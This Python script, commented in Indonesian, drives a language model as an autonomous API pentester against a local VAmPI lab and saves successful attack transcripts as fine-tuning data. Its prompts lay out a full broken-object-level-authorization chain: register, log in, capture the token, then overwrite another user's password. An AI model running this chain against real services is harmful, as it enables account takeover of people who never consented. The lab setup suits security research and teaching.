# -*- coding: utf-8 -*-
"""
CHAIN SEEDER v2 — "SEBAB-AKIBAT" (causal chaining).

Beda dari v1 (agentic_chain_vllm.py) yang GAGAL nular ke inisiatif:
  v1 cuma ngajarin LANGKAH (ketik POST /register, PUT /password) -> model niru BENTUK, nyasar pas beda situasi.
  v2 ngajarin SEBAB-AKIBAT (reason backward dari tujuan) + contoh GAGAL->SADAR->PERBAIKI + variasi tinggi,
  biar model nangkep KONSEP "mau akses punya user lain -> butuh identitas/token dulu", bukan hafal 1 jalur.

3 pilar (semua dipakai):
  1. Reasoning mundur-dari-tujuan: step-goal pakai bahasa kausal ("kamu BUTUH X karena Y").
  2. Contoh gagal->sadar: sebagian episode mulai dgn 'serang tanpa token' -> 401 -> harness tuntun model
     MENYADARI sebab (perlu auth) -> mundur ambil token -> lanjut. Model liat AKIBAT ngelewatin langkah.
  3. Variasi: victim (name1/name2), username acak, target (password), urutan. Generalisasi konsep.

Prinsip TETAP: model nulis JSON/thought sendiri (reasoning asli), tiap tool DIEKSEKUSI NYATA (tool_http),
episode diterima HANYA kalau broken_object_auth_confirmed:true. Token dinormalisasi -> $TOKEN di contoh disimpan.

Jalan:
  ~/llama-ft-env/bin/python -I ~/agentic_chain_v2.py --out ~/transcripts_chain_v2.jsonl --episodes 300 --concurrency 24
"""
import argparse, json, re, random, copy
from concurrent.futures import ThreadPoolExecutor
import sys
sys.path.insert(0, "/home/ubuntu")
import agentic_selfplay_vllm as A

VAMPI = "http://localhost:5000"
MAX_STEPS = 8

SYSTEM_CHAIN = (
    "You are an autonomous API pentester on an AUTHORIZED lab (VAmPI). Your job is a MULTI-STEP attack CHAIN "
    "where the OUTPUT of one step is the INPUT of the next. The key skill is CAUSAL REASONING: reason BACKWARD "
    "from the goal to figure out what you need first.\n\n"
    "GOAL: modify another user's resource (e.g. change user 'name1' password). "
    "CAUSAL CHAIN (reason it out): to change name1's password you must send an AUTHENTICATED request -> "
    "authentication needs a TOKEN -> a token comes from LOGIN -> login needs an ACCOUNT -> so you must REGISTER first. "
    "Therefore the order is: register -> login (grab token) -> attack with that token. "
    "If you skip a step you will be REJECTED (e.g. 401 Unauthorized) — that rejection TELLS you what you are missing.\n\n"
    'Each turn, output EXACTLY ONE JSON object. In "thought" state WHY this step is needed (the causal link), not just what.\n'
    'Tool call: {"thought":"I need a token to act as a user, and a token comes from login, so first I register","tool":"http","args":{"url":"...","method":"...","headers":{...},"json":{...},"actor":"...","victim":"..."}}\n'
    'Conclude:  {"thought":"...","done":true,"verdict":"vulnerable","vuln_class":"broken_object_auth",'
    '"evidence":"<exact tool line with broken_object_auth_confirmed:true>","analysis":"explain the causal chain: why each step enabled the next"}\n\n'
    "http returns broken_object_auth_confirmed=true when a write to ANOTHER user's object (victim != actor, victim in url) "
    "succeeds 2xx using YOUR token. That true flag is the ONLY proof. Carry the token across steps by writing "
    "Bearer $TOKEN in the Authorization header — the harness auto-fills your real token (never copy the long token yourself)."
)

# --- STEP GOALS: bahasa KAUSAL (sebab-akibat), bukan perintah mekanis ---
def _goal_register(V, user):
    return ("STEP: You cannot act as a user without an account. So FIRST, create your attacker identity. "
            "WHY: login (next step) requires credentials that exist. "
            "POST %s/users/v1/register with json username=\"%s\", password=\"Passw0rd!1\", email=\"%s@t.local\"." % (V, user, user))

def _goal_login(V, user):
    return ("STEP: You have an account but NO token yet, and without a token the server treats you as anonymous. "
            "WHY: the attack request must be authenticated, and authentication = a token from login. "
            "POST %s/users/v1/login with json username=\"%s\", password=\"Passw0rd!1\". Read auth_token from the response." % (V, user))

def _goal_attack(V, user, victim):
    return ("STEP: Now you HAVE a token (your proof of identity). USE it to do what an anonymous user never could: "
            "change ANOTHER user's password. WHY this proves the bug: the server should reject you editing someone else's "
            "object, but if it accepts your token for '%s' it is broken object-level auth. "
            "PUT %s/users/v1/%s/password with headers Authorization: Bearer $TOKEN (write literal $TOKEN), "
            "json {\"password\":\"hacked123\"}, actor=\"%s\", victim=\"%s\". Use /password, NOT /email." % (victim, V, victim, user, victim))

def _goal_premature_attack(V, user, victim):
    # SENGAJA nyuruh serang DULU tanpa token -> biar kena 401 -> model belajar sebab-akibat
    return ("STEP: Try to change user '%s' password RIGHT NOW. PUT %s/users/v1/%s/password with "
            "json {\"password\":\"hacked123\"}, actor=\"%s\", victim=\"%s\" (no Authorization header yet — just try it)." % (victim, V, victim, user, victim))


def _norm(x):
    if isinstance(x, str):
        return re.sub(r"eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{4,}", "$TOKEN", x)
    if isinstance(x, dict): return {k: _norm(v) for k, v in x.items()}
    if isinstance(x, list): return [_norm(v) for v in x]
    return x

def _is_401(result):
    return ('"status": 401' in result or '"status":401' in result
            or '"status": 403' in result or '"status":403' in result)

def _has_bola(result):
    return ('"broken_object_auth_confirmed": true' in result or '"broken_object_auth_confirmed":true' in result)


def run_chain(idx):
    A._vampi_init()
    victim = random.choice(["name1", "name2"])
    user = "atk%d" % random.randint(1000, 999999)
    # ~40% episode pakai jalur GAGAL-DULU (pilar 2: sebab-akibat lewat konsekuensi 401)
    causal_fail = (random.random() < 0.40)

    messages = [{"role": "system", "content": SYSTEM_CHAIN},
                {"role": "user", "content": (
                    "Target API: %s\nExisting victim users: name1, name2 (attack ONLY these, never invent names).\n"
                    "Reason backward from the goal. %s\nOne JSON object." % (
                        VAMPI,
                        _goal_premature_attack(VAMPI, user, victim) if causal_fail else _goal_register(VAMPI, user)))}]
    history = []
    last_token = None
    phase = ("premature" if causal_fail else "register")

    for turn in range(1, MAX_STEPS + 1):
        try:
            raw = A.vllm_chat(messages, max_tokens=420, temperature=0.6)
        except Exception as e:
            history.append({"step": turn, "error": str(e)}); break
        obj = A.extract_json(raw)
        if not obj:
            try: obj = A.extract_json(A.vllm_chat(messages, max_tokens=600, temperature=0.0))
            except Exception: pass
        if not obj:
            break
        if obj.get("done"):
            history.append({"step": turn, "model": obj, "final": True}); break
        if obj.get("tool") != "http":
            messages.append({"role": "assistant", "content": json.dumps(obj)})
            messages.append({"role": "user", "content": "Use the http tool for this chain step. One JSON object."})
            continue

        targs = obj.get("args", {}) or {}
        result = A.tool_http(targs)

        # simpan contoh dgn token dinormalisasi -> $TOKEN
        obj_store = copy.deepcopy(obj); obj_store["args"] = _norm(obj_store.get("args", {}))
        history.append({"step": turn, "model": obj_store, "tool": "http",
                        "args": _norm(copy.deepcopy(targs)), "result": result[:1200]})
        messages.append({"role": "assistant", "content": json.dumps(obj)})

        # tangkap token
        try: _rj = json.loads(result) if result.strip().startswith("{") else {}
        except Exception: _rj = {}
        if _rj.get("extracted_token"): last_token = _rj["extracted_token"]
        else:
            m = re.search(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+", result)
            if m: last_token = m.group(0)

        if _has_bola(result):
            messages.append({"role": "user", "content": (
                "TOOL RESULT:\n%s\n\n[CONFIRMED] broken_object_auth_confirmed=true — the chain worked. "
                "CONCLUDE now: verdict=vulnerable, vuln_class=broken_object_auth, evidence=this exact line, "
                "and in analysis EXPLAIN the causal chain (register gave an account -> login gave a token -> "
                "the token let you edit another user). One JSON object." % result[:900])})
            # minta model conclude
            try:
                fo = A.extract_json(A.vllm_chat(messages, max_tokens=600, temperature=0.0))
                if fo: history.append({"step": turn + 1, "model": fo, "final": True})
            except Exception: pass
            break

        # --- transisi fase BERBASIS AKIBAT (ini inti sebab-akibat) ---
        if phase == "premature" and _is_401(result):
            # model baru liat AKIBAT: ditolak. Tuntun dia MENYADARI sebabnya.
            phase = "register"
            messages.append({"role": "user", "content": (
                "TOOL RESULT:\n%s\n\n[CAUSE->EFFECT] You were REJECTED (401/403). REASON: you have no token, so the server "
                "treats you as anonymous and won't let you edit another user. The lesson: you must become an authenticated "
                "user FIRST. Reason backward: attack needs token -> token needs login -> login needs account. "
                "%s One JSON object." % (result[:800], _goal_register(VAMPI, user)))})
            continue

        if phase in ("premature", "register"):
            phase = "login"
            messages.append({"role": "user", "content": "TOOL RESULT:\n%s\n\n%s One JSON object." % (
                result[:800], _goal_login(VAMPI, user))})
            continue

        if phase == "login":
            phase = "attack"
            if last_token:
                messages.append({"role": "user", "content": "TOOL RESULT:\n%s\n\n%s One JSON object." % (
                    result[:800], _goal_attack(VAMPI, user, victim))})
            else:
                messages.append({"role": "user", "content": (
                    "TOOL RESULT:\n%s\n\nNo token captured yet — login again and read auth_token. %s One JSON object." % (
                        result[:800], _goal_login(VAMPI, user)))})
            continue

        # attack phase tapi belum bola -> dorong sekali lagi pakai $TOKEN
        messages.append({"role": "user", "content": "TOOL RESULT:\n%s\n\n%s One JSON object." % (
            result[:800], _goal_attack(VAMPI, user, victim))})

    else:
        messages.append({"role": "user", "content": "Conclude now based ONLY on tool outputs. One JSON object."})
        try:
            fobj = A.extract_json(A.vllm_chat(messages, max_tokens=600, temperature=0.0))
            if fobj: history.append({"step": MAX_STEPS + 1, "model": fobj, "final": True, "forced": True})
        except Exception: pass

    is_chain, chain_ev = A._detect_chain(history)
    confirmed = any(_has_bola(str(h.get("result", ""))) for h in history)
    return {"episode": idx, "target": VAMPI + "/users/v1/" + victim,
            "chain_confirmed": is_chain or confirmed, "chain_evidence": chain_ev,
            "bola_confirmed": confirmed, "causal_fail_path": causal_fail,
            "distinct_flags": sorted(set(f for h in history for f in A._flags_in(str(h.get("result", ""))))),
            "multi_bug": True, "transcript": history}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", required=True)
    ap.add_argument("--episodes", type=int, default=300)
    ap.add_argument("--concurrency", type=int, default=24)
    args = ap.parse_args()
    for _ in range(60):
        try:
            A.SESSION.get("http://127.0.0.1:8000/v1/models", timeout=5).raise_for_status(); break
        except Exception:
            import time; time.sleep(5)
    A._vampi_init()
    print("[chain-v2] mulai episodes=%d concurrency=%d" % (args.episodes, args.concurrency), flush=True)
    done = ok = okfail = 0
    with ThreadPoolExecutor(max_workers=args.concurrency) as ex:
        futs = [ex.submit(run_chain, i) for i in range(args.episodes)]
        with open(args.out, "w", encoding="utf-8") as fo:
            for fut in futs:
                r = fut.result(); done += 1
                if r.get("bola_confirmed"):
                    ok += 1
                    if r.get("causal_fail_path"): okfail += 1
                fo.write(json.dumps(r, ensure_ascii=False) + "\n")
                if done % 20 == 0:
                    print("  done=%d/%d chain_sukses=%d (via gagal->sadar=%d)" % (done, args.episodes, ok, okfail), flush=True)
    print("[chain-v2] DONE. episodes=%d chain_sukses(bola)=%d (causal-fail-path sukses=%d) -> %s" % (
        args.episodes, ok, okfail, args.out), flush=True)

if __name__ == "__main__":
    main()
